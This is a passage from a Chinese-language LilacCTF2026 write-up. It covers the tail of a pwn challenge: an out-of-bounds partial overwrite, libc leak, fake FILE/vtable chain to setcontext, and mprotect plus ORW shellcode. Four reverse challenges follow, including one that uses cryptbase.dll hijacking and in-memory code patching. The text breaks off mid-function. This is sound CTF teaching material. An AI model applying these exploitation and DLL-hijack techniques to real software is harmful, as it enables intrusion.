当 idx 贴近边界时，4 字节写会越过允许区间末尾，形成 3 字节溢出。
这种溢出更适合做部分覆盖，保留高字节不动，只改低字节实现定向偏移。

阶段一做程序基址泄露。
用越界写把某个参与计算的指针挪到可观测位置，再通过执行结果拿到一个可解释为指针的返回值。
材料里用固定偏移把该指针还原为程序基址，示例偏移是 0x4060。

阶段二做 libc 基址泄露。
沿同样的读写路径读取 libc 内部全局对象指针，材料以 _IO_2_1_stderr_ 为锚点。
输出通常拆成低 32 bit 与高 32 bit 两段，需要按顺序拼回 64 bit 指针。
用该指针减去符号偏移得到 libc 基址，随后可以定位 system 、 setcontext 、 mprotect 等关键符号。

阶段三把越界写扩展成可用的任意写。
利用 case 0 的 4 字节写组合出 8 字节写，先写低 4 字节再写高 4 字节。
选择程序数据段内稳定地址作为伪造区，在靠近全局数组的位置布置 fake file 结构与 vtable 指针。
思路上接近 house of apple2，把一次正常的 IO 路径转成间接调用，最终落到 libc gadget。

触发点来自错误分支的 IO。
材料通过改写 pid 等字段引导程序走到 perror 类错误分支，从而触发 stderr 相关 IO 路径。
命中伪造对象后通过 vtable 派发把执行流导向 setcontext ，把栈与寄存器切到完全可控区域，进入更稳定的 ROP 阶段。

最终闭环可以选择 ORW。
用 mprotect 把伪造区所在页改成可执行，再跳转到 ORW shellcode 读取目标文件并输出。
若环境不允许外连，优先用 open read write 输出到标准输出，避免把带外网络当作唯一通道。

伪造布局可以按一段内存图去对照脚本。

| 1 2 3 4 5 |

```
1

2

3

4

5
```

| 数据段伪造区 fake FILE 结构字段 指向 vtable 的指针 可控 ROP 区 ORW shellcode 与路径字符串 |

```
数据段伪造区

 fake FILE 结构字段

 指向 vtable 的指针

 可控 ROP 区

 ORW shellcode 与路径字符串
```

当前仓库缺可执行程序与 libc，关键偏移与结构体布局无法本地核对，提交版按材料保留可迁移的利用链路与复验要点。

越界写的编码方式在脚本里很关键，片段如下。

| 1 2 3 4 5 6 7 |

```
1

2

3

4

5

6

7
```

| def vm_pack ( opcode , reg1 , reg2 , idx , val ): return ( reg1 << 52 ) | ( reg2 << 48 ) | ( idx << 32 ) | ( val & 0xFFFFFFFF ) payload0 = vm_pack ( 0 , 0 , 0 , 0x10000 - 2 , 0x8c010000 ) send_u64 ( payload0 ) # 之后用同一原语泄露 text 与 libc, 再布置控制流 |

```
def
 
vm_pack
(
opcode
,
 
reg1
,
 
reg2
,
 
idx
,
 
val
):

 
return
 
(
reg1
 
<<
 
52
)
 
|
 
(
reg2
 
<<
 
48
)
 
|
 
(
idx
 
<<
 
32
)
 
|
 
(
val
 
&
 
0xFFFFFFFF
)

payload0
 
=
 
vm_pack
(
0
,
 
0
,
 
0
,
 
0x10000
 
-
 
2
,
 
0x8c010000
)

send_u64
(
payload0
)

# 之后用同一原语泄露 text 与 libc, 再布置控制流
```

来源：主： 部分writeup/LilacCTF2026 writeup by Arr3stY0u.md ；补： 部分writeup/pwn部分.md

## Reverse

这一组以“还原校验/加密逻辑 → 构造满足条件的输入或直接解密”为主；整理版强调：常量从哪来、怎么验证。

### JustRom

题目概览：给一份 rom.bin ，题面不告知架构与加载地址。
ROM 内有一套极简字节码 VM 与校验函数，
目标是构造能通过校验的 32 bytes 输入并得到 LilacCTF{...} 。

#### 架构指纹与关键偏移

rom.bin 约 80 KiB，开头是一整片无条件跳转表，
跳转目标集中在 0x4000 附近，很像 SPARC 的 trap table。
按 SPARC v8 且 big-endian 载入后可以得到连续指令流，
而按 little-endian 会出现大量无意义指令与断裂控制流。

这类 ROM 的第一步不需要强行跑起来。
只要找到一条能自洽的反汇编视角即可。
在这个样本里，big-endian 下控制流密度很高，
而 little-endian 下几乎处处是无效组合，这个对比足够做架构指纹。

文件本身还有一个很直观的结构信号。
开头跳表区域占比很大，后半段才出现更密集的运算指令。
这也符合 trap table 加上实际固件代码的常见排布。
仓库里附带了一张 rom.bin 的可视化图，用来辅助确认这种分段感。
图里左侧跳表区域呈现大块高密度结构，右侧才是更碎的运算指令区。
对照它能更快决定反汇编的起点与关注的代码段。
如果需要复现这张图，按 byte 值把 rom.bin 画成灰度图即可。

对解题最有用的偏移有几处。
VM 主循环在 0x4d20 附近，负责读 opcode 并更新 tape。
校验函数在 0x4ab0 附近，负责生成 keystream 并比较输入。
keystream 初始化在 0x409c ，轮函数 core 在 0x4238 。
进入 VM 前还会比较常量 0x4e4f454c ，
按 ASCII 是 NOEL ，更像环境握手而不是校验关键。

NOEL 这四个字节对定位也很友好。
它往往出现在进入主循环前的状态检查里。
从这里向前后跟几次跳转，就能收敛到 VM 入口与校验入口。
整理版不需要完整模拟外设，只要确认关键函数的语义即可。

#### VM 输入通道

VM 每次从一个 MMIO 地址读入 1 byte opcode，
维护一个 idx 指针，操作一段 1 byte tape。
tape 的前 32 bytes 是最终校验用的输入区。
每处理完一条 opcode，程序会回写 ACK 值，便于外部驱动同步。

opcode 输入地址是 0x42000200 ，方向为读。
tape 区基址是 0x42000000 ，方向为读写，以 idx 做偏移。
成功输出地址是 0x42000100 ，方向为写。
ACK 地址也是 0x42000200 ，方向为写，回写值为 0xff 。

opcode 集合很小，足够把任意 byte 从 0 构造出来。 0x10 idx 置零。 0x11 idx 加一。 0x22 idx 减一。 0x33 tape[idx] 清零。 0x44 tape[idx] 加一。 0x55 tape[idx] 乘二。 0xee 触发校验。

#### 校验等式与输入恢复

校验函数先在栈上拼出两段 32 bytes 常量 A 与 B，
逐字节异或得到 $X$。
随后生成一段 ChaCha like keystream，取前 32 bytes。
比较条件等价于

因此可以直接解出

常量 A 与 B 的还原比看起来更费劲一点。
原因不是运算复杂，而是落栈方式容易被反编译器误判。
在 SPARC v8 里， std 会把一对寄存器按顺序写到栈上。
一些工具会把这类指令标成 invalid，
但只要按寄存器对与偏移递增顺序把 32 bit word 拼回去即可。

我用常量 A 做自检。
它在还原后是一段可读 ASCII 文本，
这能快速确认端序与写栈顺序都没有搞反。
常量 B 则更像随机值，主要用于和 A 做异或得到目标 $X$。

keystream 部分同样有一个自检点。
常量区里能读到 apxe3 dnyb-2k et 这类反序字符串。
把它按 32 bit word 并以 little-endian 解释后，
恰好对应 ChaCha 的 sigma 常量，这能确认你走在正确的算法族上。

state 的 key 与 nonce 在 ROM 内是硬编码的。
key 区看起来非常刻意，带有 deadbeef 一类模式值，
nonce 区则是连续的 AAAA BBBB CCCC 。
counter 固定为 1，所以 keystream 是完全可复现的。
剩下就是把 core 的轮数与输出序列化方式对齐。

轮数判断来自循环计数器的步进。
它每次加二并与七比较，因此一共跑四次 double-round，
最终等价于 8 rounds 的 ChaCha like core。

A 与 B 的拼装来自 SPARC 的 sethi 与 or 组合，
并通过 std 成对写寄存器落到栈上。
一些反汇编器会把 std 标成 invalid，
但只要按寄存器对与写栈顺序把 32 bit word 拼接起来，
就能稳定还原出两段 32 bytes 常量。
常量 A 在还原后是可读 ASCII，
这是最方便的自检信号。

keystream 的 word 序列化端序是本题的主要坑点。
比较发生在字节序列上，
keystream 的 32 bit word 需要按 little-endian 序列化成 bytes 才能对齐。
如果序列化端序写反，
解出的 input 往往不可读，且 VM 写入后校验必然失败。

我一般会把端序问题拆成两次验证。
先在本地算出 input 的 32 bytes，看它是否接近可读文本。
再把算出的 bytes 喂给 VM 构造逻辑，确认能触发成功分支。
两步都通过时，端序与常量拼装基本就稳定了。
随后只要按题面提交即可，整理版统一写为 LilacCTF{...} 。

#### 写入 tape 与触发校验

tape 的每个 byte 从 0 起步。
先用 0x33 清零，
再用 0x55 做乘二与 0x44 做加一，按位构造目标值。
每写完一个 byte 用 0x11 把 idx 移到下一格，
重复 32 次后发送 0xee 触发校验即可。

re/JustRom/solve.py 会自动提取 A B 与 keystream，
算出 32 bytes 输入并输出对应的 VM bytecode。
如果 VM 执行无回显，通常是没有等待 ACK，
如果 A 不可读，通常是 std 写栈顺序拼错。

解题脚本里 ChaCha like core 与 VM 编码核心如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31
```

| def rotl32 ( x , n ): return (( x << n ) & 0xFFFFFFFF ) | ( x >> ( 32 - n )) def quarter_round ( a , b , c , d ): a = ( a + b ) & 0xFFFFFFFF d ^= a d = rotl32 ( d , 16 ) c = ( c + d ) & 0xFFFFFFFF b ^= c b = rotl32 ( b , 12 ) a = ( a + b ) & 0xFFFFFFFF d ^= a d = rotl32 ( d , 8 ) c = ( c + d ) & 0xFFFFFFFF b ^= c b = rotl32 ( b , 7 ) return a , b , c , d def vm_program_for_bytes ( data ): prog = bytearray () prog . append ( 0x10 ) for i , b in enumerate ( data ): prog . append ( 0x33 ) for bit in range ( 7 , - 1 , - 1 ): prog . append ( 0x55 ) if ( b >> bit ) & 1 : prog . append ( 0x44 ) if i != len ( data ) - 1 : prog . append ( 0x11 ) prog . append ( 0xEE ) return bytes ( prog ) |

```
def
 
rotl32
(
x
,
 
n
):

 
return
 
((
x
 
<<
 
n
)
 
&
 
0xFFFFFFFF
)
 
|
 
(
x
 
>>
 
(
32
 
-
 
n
))

def
 
quarter_round
(
a
,
 
b
,
 
c
,
 
d
):

 
a
 
=
 
(
a
 
+
 
b
)
 
&
 
0xFFFFFFFF

 
d
 
^=
 
a

 
d
 
=
 
rotl32
(
d
,
 
16
)

 
c
 
=
 
(
c
 
+
 
d
)
 
&
 
0xFFFFFFFF

 
b
 
^=
 
c

 
b
 
=
 
rotl32
(
b
,
 
12
)

 
a
 
=
 
(
a
 
+
 
b
)
 
&
 
0xFFFFFFFF

 
d
 
^=
 
a

 
d
 
=
 
rotl32
(
d
,
 
8
)

 
c
 
=
 
(
c
 
+
 
d
)
 
&
 
0xFFFFFFFF

 
b
 
^=
 
c

 
b
 
=
 
rotl32
(
b
,
 
7
)

 
return
 
a
,
 
b
,
 
c
,
 
d

def
 
vm_program_for_bytes
(
data
):

 
prog
 
=
 
bytearray
()

 
prog
.
append
(
0x10
)

 
for
 
i
,
 
b
 
in
 
enumerate
(
data
):

 
prog
.
append
(
0x33
)

 
for
 
bit
 
in
 
range
(
7
,
 
-
1
,
 
-
1
):

 
prog
.
append
(
0x55
)

 
if
 
(
b
 
>>
 
bit
)
 
&
 
1
:

 
prog
.
append
(
0x44
)

 
if
 
i
 
!=
 
len
(
data
)
 
-
 
1
:

 
prog
.
append
(
0x11
)

 
prog
.
append
(
0xEE
)

 
return
 
bytes
(
prog
)
```

来源： re/JustRom/JustROM.md 、 re/JustRom/solve.py

### Kilogram

题目概览：给 Windows 程序 chall.exe 与加密文件 flag.enc 。程序解密后得到一张图片，从图片中读出提交内容。

#### 附件形态与复现建议

目录里通常同时有 chall.exe 与 chall_unpacked.exe chall.exe 适合直接运行与动态观测 chall_unpacked.exe 更适合静态分析整体数据流与算法 flag.enc 头部有固定魔数，便于反查解密入口

#### flag.enc 文件结构

偏移 0x00 长度 8 是固定魔数。
偏移 0x08 长度 64 是 masked_var170 。
偏移 0x48 长度 32 是 var150 。
偏移 0x68 起到文件末尾前是 ciphertext。
文件末尾还有 16 bytes 的 tag。
提取 var150 时建议直接读 0x48 处的 32 bytes，避免把末尾 tag 混入
提取 masked_var170 时建议直接读 0x08 处的 64 bytes，后续 XOR 还原更直观
正文 ciphertext 从 0x68 开始，离线解密时先把末尾 16 bytes 当作 tag 去掉
解密后的图片文件头应匹配 JPEG 或 PNG 等常见魔数
若图片头不对，优先检查 S 初始化常数与 keystream 取法是否与程序一致

解题主线是先还原 var170 再解正文 ciphertext 得到图片
尾部 tag 在离线解出图片这一步可以先不依赖，优先保证图片可打开

#### 整体数据流

从 flag.enc 读取 masked_var170 与 var150 由 var150 通过 KDF 得到 var110 用 var110 生成 mask 解出 var170 用 var170 生成 keystream 解密 ciphertext
解密产物是图片，最终用 OCR 或直接查看得到提交字符串

#### 用魔数快速定位解密入口

flag.enc 的魔数是固定字节串，适合在二进制里做字符串或常量搜索
通过对魔数的交叉引用可快速落到读取文件与分段解析的函数
沿调用链向下即可看到 mask 还原与正文 XOR 的实现
这一步在 chall_unpacked.exe 上更直观，因为壳逻辑更少

#### 流加密主体为 RC4 like

先做一套 KSA 生成 256 byte 状态表 S
初始化不是 S 等于 i，而是 S 等于 i 加常数后再做置换
置换过程仍是 256 次迭代，按 key 循环更新 j 并交换 S[i] 与 S[j]
keystream 生成比标准 RC4 更简单，直接取 S 的循环索引，不做双指针 PRGA
解密与加密同构，都是 ciphertext XOR keystream 得到 plaintext

#### masked_var170 的含义

文件里保存的不是正文真实 key，而是被 mask 的 64 bytes
先用 var110 走同一套 KSA 得到 S_mask 对每个字节执行 XOR，可把 masked_var170 还原成 var170

#### var110 的获取策略

KDF 代码在程序内部，直接硬逆通常会被壳与复杂依赖拖慢
更稳定的路线是黑盒借用程序计算，把 var110 导出后再做离线解密
仓库提供 re/Kilogram/cryptbase_proxy.c ，通过替换 cryptbase.dll 劫持加载流程
DLL 在初始化阶段起线程，等待壳把目标代码解开到内存
线程按模块基址加固定 RVA 调用内部 KDF，把输入常量与 var150 送入并拿到 64 bytes 输出
输出会写到固定文件供脚本读取

#### KDF 的输入输出关系

固定字符串来自程序内常量，作为 KDF 的固定输入之一。 var150 来自 flag.enc ，长度 32 bytes，是 KDF 的可变输入。 var110 是 KDF 输出，长度 64 bytes，用于生成 mask。 masked_var170 来自 flag.enc ，长度 64 bytes，是被 mask 的正文 key。 var170 由 XOR 还原得到，长度 64 bytes，是正文解密 key。

#### mask 还原的等式表达

先用 var110 生成 S_mask 对 i 从 0 到 63 执行 var170[i] 等于 masked_var170[i] XOR S_mask[i] 得到 var170 后再生成 S_enc ，对 ciphertext 做 XOR 得到 plaintext
这一组等式可直接写成离线脚本，不需要依赖程序内部的校验分支

#### KSA 的文字版伪代码

S 初始化为 256 byte，元素为 i 加常数后取低 8 bit
j 置零
对 i 从 0 到 255 迭代
j 加 S[i] 加 key 的循环索引字节，再取低 8 bit
交换 S[i] 与 S[j]
keystream 不做 PRGA 双指针，只按 i 的循环索引取 S 的值

#### DLL 劫持的环境变量与输出

KG_COMPUTE110 启用导出 var110 ，建议设为 1。 KG_VAR150_HEX 传入 var150 的 hex，长度应为 64。
输出文件用于写出 var110 ，默认位置是 C:\\var110.bin 。

#### 可复核的静态地址信息

KDF 入口在脱壳镜像中位于固定 RVA
运行时调用时需要用模块基址加 RVA 得到真实地址
这一地址信息只用于黑盒导出，离线解密不依赖其具体数值

#### 尾部 tag 的处理策略

文件末尾 16 bytes 在程序中用于完整性校验或附加信息
为了先拿到图片，可优先只解密正文并验证图片能正常打开
若需要补全校验逻辑，可再回到二进制中定位 tag 的计算方式做复验

#### DLL 劫持实现要点

通过同名 cryptbase.dll 被优先加载，达到在进程启动早期执行自定义代码
导出函数保持兼容，避免程序因找不到符号而退出
自定义线程需要等待壳把解密函数映射到可执行内存，否则会在早期调用阶段崩溃
导出完成后把 var110 写到固定文件，供离线脚本读取并继续解密

#### 离线闭环流程

从 re/Kilogram/flag.enc 读取 var150 的 32 bytes，并转成 hex 作为环境变量输入
运行 chall.exe 并确保 cryptbase.dll 覆盖生效，得到导出的 var110 文件
用 var110 解 mask 得到 var170 ，再用 var170 解密正文 ciphertext
得到图片后校验文件头与尺寸，最后用 OCR 提取 LilacCTF{...} 占位格式的提交内容

#### 复现操作的最小命令集合

xxd -p -s 0x48 -l 0x20 re/Kilogram/flag.enc 提取 var150 把 re/Kilogram/cryptbase_proxy.dll 改名为 cryptbase.dll 并放入 chall.exe 同目录
设置环境变量把 var150 传入并运行 chall.exe 读出导出的 var110 文件，再跑离线脚本生成图片并 OCR

#### 排障清单

若导出的 var110 为空或长度异常，优先检查 DLL 是否被加载，以及 wait 逻辑是否等到壳解密完成
若解密结果不是有效图片，优先检查 var150 提取偏移与 hex 长度是否正确
若图片可打开但 OCR 失败，先手工放大对比字符，再调整 OCR 语言与阈值

cryptbase.dll 里用于 patch 跳转的核心片段如下。

| 1 2 3 4 5 6 7 8 9 |

```
1

2

3

4

5

6

7

8

9
```

| // 0x75 0xAF is a short jne, patch to NOP NOP if ( addr [ 0 ] == 0x75 && addr [ 1 ] == 0xAF ) { DWORD oldProt = 0 ; VirtualProtect ( addr , 2 , PAGE_EXECUTE_READWRITE , & oldProt ); addr [ 0 ] = 0x90 ; addr [ 1 ] = 0x90 ; FlushInstructionCache ( GetCurrentProcess (), addr , 2 ); VirtualProtect ( addr , 2 , oldProt , & oldProt ); } |

```
// 0x75 0xAF is a short jne, patch to NOP NOP

if
 
(
addr
[
0
]
 
==
 
0x75
 
&&
 
addr
[
1
]
 
==
 
0xAF
)
 
{

 
DWORD
 
oldProt
 
=
 
0
;

 
VirtualProtect
(
addr
,
 
2
,
 
PAGE_EXECUTE_READWRITE
,
 
&
oldProt
);

 
addr
[
0
]
 
=
 
0x90
;

 
addr
[
1
]
 
=
 
0x90
;

 
FlushInstructionCache
(
GetCurrentProcess
(),
 
addr
,
 
2
);

 
VirtualProtect
(
addr
,
 
2
,
 
oldProt
,
 
&
oldProt
);

}
```

来源： re/Kilogram/Kilogram.md 、 re/Kilogram/cryptbase_proxy.c 、 re/Kilogram/flag.enc

### NineApple

题目概览：iOS App 让你绘制九宫格解锁轨迹。程序把轨迹转换成数字串，再映射成字符并逐位拼出最终提交内容 LilacCTF{...} 。

#### 题面提示与输入模型

题面强调 Android Human 与 Apple Human，App 又提示 draw an unlock pattern，可直接联想到 Android 九宫格 pattern lock
常见编号是从左上到右下为 1 到 9

第一行是 1 2 3。
第二行是 4 5 6。
第三行是 7 8 9。

一条轨迹可以表示为由 1 到 9 组成的字符串，例如 1478 表示按顺序经过 1 4 7 8

#### 静态信息快速定位

可执行文件在 re/NineApple/Nine.app/Nine ，为 Mach-O arm64 re/NineApple/Nine.app/Info.plist 能确认 App 基本信息，便于确定是 iPhoneOS 侧构建
直接查看 __TEXT,__cstring 能看到 weight target_all map_list 等变量名与提示文本
用 strings -a 能看到大量只由 1 到 9 组成的短串，进一步佐证轨迹数字串模型

#### 附件检查

题目包解压后应得到 Nine.app 。
主程序 re/NineApple/Nine.app/Nine 应为 Mach-O arm64。 __TEXT,__cstring 里能直接看到 weight target_all map_list 等关键名字。 strings 输出里会出现大量由 1 到 9 组成的 pattern 串，方向就基本确定。

#### 核心常量与对应职责

weight 是每个位置的权重，元素类型是 UInt64，典型长度是 9，提取位置在 __DATA,__data 。 target_all 是每位字符的目标 key，元素类型是 UInt64，典型长度是 33，提取位置在 __DATA,__data 。 map_list 是字符与轨迹映射，元素是 pair 列表，典型长度是 39，提取位置在 __DATA,__data 附近的字符串区。

#### 核心计算公式

程序对每条 pattern 做逐位乘权累加，得到一个 64 bit key
计算过程只使用 pattern 的实际长度，不要求补齐到 9 位
伪代码要点如下
acc 置零
对 i 从 0 开始递增
digit_i 取 pattern 第 i 位字符的十进制数值
acc 加 weight[i] 乘 digit_i

#### 反汇编侧证据链

用 otool -tvV re/NineApple/Nine.app/Nine 反汇编，可看到 64 bit 乘法与加法累加的指令序列
常见形态是先做乘法高位检查，再把乘积加到累加器并写回
这说明 key 计算确实是逐位乘权累加，而不是哈希或加密函数

#### 为什么不需要跑 App

三组常量都静态存放在二进制里
解题仅依赖读取常量与执行纯计算，不依赖 UI 与运行态事件
因此可直接离线抽取 weight target_all map_list 并解码

#### 定位 __DATA,__data 的 file offset

用 otool -l re/NineApple/Nine.app/Nine 找到 __DATA 段中 __data section 的 offset 与 size
offset 是文件内偏移，可直接用 xxd -s 或脚本读文件
本题 weight 与 target_all 就位于 __DATA,__data 内，且 count 字段非常醒目

#### 关键偏移与期望值

__DATA,__data 起点模板 offset 是 0x10318 ，值不固定，以 otool -l 输出为准。 weight 模板 offset 在 0x10320 ，count 期望为 9，对应九宫格最大长度。 target_all 模板 offset 在 0x10390 ，count 期望为 33，对应最终字符串长度。 map_list 模板 offset 在 0x104c0 ，count 期望为 39，对应字符集覆盖数字与符号。

#### Swift 静态数组模板的实用结构

在本题里可把数组视为一个模板头部加元素区
count 与 capacity 在模板头部，元素紧随其后

count 字段在相对模板偏移 + 0x10 。
capacity 字段在相对模板偏移 + 0x18 。
elements 在相对模板偏移 + 0x20 ，后面紧跟连续元素区。

#### 从二进制提取 weight 与 target_all

weight 的模板 file offset 在 0x10320 附近，解析出的 count 应为 9 target_all 的模板 file offset 在 0x10390 附近，解析出的 count 应为 33
两者元素均按 little-endian 的 UInt64 解释
只要 count 不符合预期，说明偏移或端序有误，应先修正再继续

#### weight 的 9 个权重值

idx 0 对应 0x275b6f7ff 。
idx 1 对应 0x3479e9ff 。
idx 2 对应 0x040960c4 。
idx 3 对应 0x0049d00e 。
idx 4 对应 0x0004ebbc 。
idx 5 对应 0x00004ebb 。
idx 6 对应 0x000004a1 。
idx 7 对应 0x00000041 。
idx 8 对应 0x00000003 。

#### target_all 的部分样本

idx 0 对应 0x3662ec5c7 。
idx 1 对应 0xdf874e97b 。
idx 2 对应 0x363e04557 。
idx 3 对应 0x5323b1e9f 。
idx 4 对应 0xfeb8eb893 。
idx 5 对应 0x5dda09e1a 。

#### 对照检查点

weight 的元素数量必须为 9 target_all 的元素数量必须为 33 target_all 的每个元素应能被翻译为一个字符
拼出的字符串应包含固定前缀与后缀，提交时以 LilacCTF{...} 占位展示

#### 提取 map_list 的关键观察

在 strings 输出里存在一个明显的分隔标记，后面紧跟大量 pattern 串
用二进制 grep 先定位其中一个 pattern 例如 1478 的 file offset
在该区域上方可看到一个 count 字段，本题为 39，说明 map_list 有 39 组 pair
map_list 的模板 file offset 在 0x104c0 附近

#### Swift small string 的离线解码

每个字符串占 16 bytes
前 15 bytes 是 ASCII 与 0 padding
最后 1 byte 是 tag，可忽略
解码方法是取前 15 bytes，遇到 0 截断，再按 UTF 8 解释

#### map_list 的两列谁在前谁在后

从二进制布局看，每个 pair 的一列是长的数字串，另一列是单字符
解析时应把数字串当作 pattern，把单字符当作输出字符
若把两列读反，会导致反查表无法覆盖 target_all 建议先把任意一组 pair 打印出来做人工核对，再批量解析

#### map_list 的 pair 结构

每个 pair 占 32 bytes
前 16 bytes 是 pattern 字符串
后 16 bytes 是对应的单字符
读完 39 组 pair 就能得到字符到 pattern 的完整映射

#### map_list 解析结果

L 对应 pattern 1478 。 i 对应 pattern 582 。 l 对应 pattern 147 。 a 对应 pattern 2147859 。 c 对应 pattern 6589 。 { 对应 pattern 248 。 1 对应 pattern 125879 。 0 对应 pattern 2587413 。 S 对应 pattern 321456987 。 _ 对应 pattern 789 。 / 对应 pattern 27 。 \\ 对应 pattern 18 。 N 对应 pattern 7415963 。 d 对应 pattern 825479 。 w 对应 pattern 1475963 。 n 对应 pattern 4758 。 3 对应 pattern 23598 。 f 对应 pattern 21745 。 r 对应 pattern 475 。 y 对应 pattern 14257 。 o 对应 pattern 58746 。 u 对应 pattern 47869 。 } 对应 pattern 157 。 2 对应 pattern 125478 。 4 对应 pattern 14528 。 5 对应 pattern 214587 。 6 对应 pattern 458712 。 7 对应 pattern 1238 。 9 对应 pattern 893256 。 A 对应 pattern 74269 。 G 对应 pattern 32478965 。 V 对应 pattern 183 。 T 对应 pattern 13258 。 P 对应 pattern 45217 。 M 对应 pattern 7418369 。 W 对应 pattern 1472963 。 Q 对应 pattern 42689 。 H 对应 pattern 1745639 。 K 对应 pattern 24718 。

#### 离线解码流程

对每个字符的 pattern 计算 key
建立 key 到字符的反查表
遍历 target_all ，把每个目标 key 用反查表翻译成字符
依次拼接得到最终提交字符串 LilacCTF{...}

#### 实现细节建议

先写一个读取函数，按模板偏移读出 count 与元素区
解析 map_list 时按 32 bytes 为步长推进，先读 pattern 再读字符
计算 key 时 digit_i 取十进制值，不要用字符的 ASCII 值
反查表建议用字典，key 唯一映射到字符，若出现冲突优先排查解析方向

#### 一致性验证与排障

用映射表中的任意一组样本做自检，例如某字符对应 pattern 1478 ，计算结果应能在 target_all 中找到
若自检失败，优先检查 count 解析偏移与 endianness
若出现无法翻译的 target，优先检查 map_list 的两列是否读反，或 small string 的解码是否把 tag 当成内容
只要三组常量读对，整个解码不依赖 UI 与运行环境

#### 常见错误与修正方向

解析 __DATA,__data 时偏移对不上，优先重新用 otool -l 确认 offset
UInt64 解读结果异常，优先确认是 little-endian
small string 解码出现乱码，优先确认只取前 15 bytes 并在 0 处截断
map_list 解析后字符集过小，说明模板起点可能偏移了 16 bytes 或 32 bytes
反查表能建立但解不全 target_all ，说明有一组常量被读错或两列读反

#### 溢出检查的含义

反汇编里出现 umulh 与 adds 的条件跳转
这说明程序在乘法与加法时做了 64 bit 溢出检查
一旦溢出会走失败分支，因此离线求值也应保持在 64 bit 范围内
常量与 pattern 设计应保证不会触发溢出分支
离线实现若用 Python int 不会自然溢出，但仍建议按 64 bit 约束对齐
最稳做法是每一步都对结果做 & 0xffffffffffffffff 截断
再对照任意一组样本 key，确认与二进制计算结果一致

pattern 到 key 的计算可以写成下面的式子。

对应的离线实现片段如下。

| 1 2 3 4 5 6 7 8 9 10 11 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11
```

| def key_from_pattern ( pat , weight ): acc = 0 for i , ch in enumerate ( pat ): acc += weight [ i ] * int ( ch ) return acc char_by_key = {} for ch , pat in map_list . items (): char_by_key [ key_from_pattern ( pat , weight )] = ch out = '' . join ( char_by_key [ x ] for x in target_all ) |

```
def
 
key_from_pattern
(
pat
,
 
weight
):

 
acc
 
=
 
0

 
for
 
i
,
 
ch
 
in
 
enumerate
(
pat
):

 
acc
 
+=
 
weight
[
i
]
 
*
 
int
(
ch
)

 
return
 
acc

char_by_key
 
=
 
{}

for
 
ch
,
 
pat
 
in
 
map_list
.
items
():

 
char_by_key
[
key_from_pattern
(
pat
,
 
weight
)]
 
=
 
ch

out
 
=
 
''
.
join
(
char_by_key
[
x
]
 
for
 
x
 
in
 
target_all
)
```

来源： re/NineApple/NineApple.md 、 re/NineApple/Nine.app/Nine

### ezPython

题目概览：PyInstaller 打包的 Windows 程序。核心校验对花括号内 16 bytes 做分组加密，再与常量对比。

#### 解包与文件定位

运行 re/ezPython/pyinstxtractor.py 可把 main.exe 的内置文件系统解出
解包目录中关键文件是 main.pyc 与 myalgo.pyc 还有 crypto.pyc 等辅助模块，用于提供基础运算与打包环境

#### 字节码版本注意点

main.pyc 与 myalgo.pyc 属于 Python 3.9 的字节码格式
复现时建议用 Python 3.9 去 dis 与 marshal，避免版本差异导致的反汇编偏差

#### 交互侧可见特征

main.pyc 会先解码一段欢迎语与提示语并输出
读取输入后若校验失败会打印错误提示并退出
这些提示可用于确认解包出的字节码与本地运行环境一致

#### main 侧的输入约束

前后缀固定，整体长度固定
取花括号内 16 个字符作为 inner
main 直接对 inner 做 UTF 8 编码，并要求编码结果恰好为 16 bytes
这隐含 inner 必须全 ASCII，否则 UTF 8 会把非 ASCII 编成多字节导致长度变化
编码后的 16 bytes 会按 little-endian 拆成 4 个 32 bit 整数，作为后续算法输入

#### 固定 key 与固定目标 res

key 由固定字符串拆成 4 个 32 bit word，属于常量 key
res 是 4 个固定 32 bit 常量，main 会把加密输出与 res 逐项比较
因此只要能逆回输入块，就能直接得到唯一候选 inner bytes

#### myalgo 侧的算法结构

myalgo.btea 是 XXTEA 与 BTEA 的变体，只实现加密方向
delta 为常量，轮数 q 由 n 决定，本题 n 等于 4
核心轮函数是移位异或加法的组合，并在每步做 32 bit 截断
由于该结构在 128 bit 状态上是双射，给定 res 对应的输入块唯一

#### 逆运算与复验闭环

re/ezPython/solve.py 实现了逆过程，按与加密同样的 q 轮数反向迭代
每一步把加法换成减法，并把 sum 以 delta 逆向递减
解出候选后再调用原 myalgo.btea 回灌加密，检查能否回到 res
只要回灌通过，说明逆过程与端序拆包方式一致

#### 无解结论的原因

re/ezPython/solve.py 得到的 16 bytes 候选包含大量非 ASCII 值
这些 bytes 无法由 inner 的 UTF 8 编码得到
结合 main 对长度与格式的强约束，可推导出本仓库附件在标准语义下无解

#### 版本不一致的判定与后续动作

部分writeup/RE_ezPython.md 给出的结果更像来自另一份附件版本
若线上判题能通过，说明远端校验逻辑或附件与本仓库不同
建议先对齐附件版本与哈希，再重新确认 main 是否仍使用 UTF 8 编码与固定长度约束

逆过程里最关键的 btea_decrypt 如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17
```

| def mx ( y , z , sum_ , k , p , e ): return ((( z >> 5 ) ^ ( y >> 2 )) + (( y << 3 ) ^ ( z << 4 ))) ^ (( sum_ ^ y ) + ( k [( p & 3 ) ^ e ] ^ z )) def btea_decrypt ( v , k , delta = 0x45555254 ): n = len ( v ) q = 6 + 52 // n sum_ = ( q * delta ) & 0xFFFFFFFF y = v [ 0 ] while sum_ != 0 : e = ( sum_ >> 2 ) & 3 for p in range ( n - 1 , 0 , - 1 ): z = v [ p - 1 ] y = v [ p ] = ( v [ p ] - mx ( y , z , sum_ , k , p , e )) & 0xFFFFFFFF z = v [ n - 1 ] y = v [ 0 ] = ( v [ 0 ] - mx ( y , z , sum_ , k , 0 , e )) & 0xFFFFFFFF sum_ = ( sum_ - delta ) & 0xFFFFFFFF return v |

```
def
 
mx
(
y
,
 
z
,
 
sum_
,
 
k
,
 
p
,
 
e
):

 
return
 
(((
z
 
>>
 
5
)
 
^
 
(
y
 
>>
 
2
))
 
+
 
((
y
 
<<
 
3
)
 
^
 
(
z
 
<<
 
4
)))
 
^
 
((
sum_
 
^
 
y
)
 
+
 
(
k
[(
p
 
&
 
3
)
 
^
 
e
]
 
^
 
z
))

def
 
btea_decrypt
(
v
,
 
k
,
 
delta
=
0x45555254
):

 
n
 
=
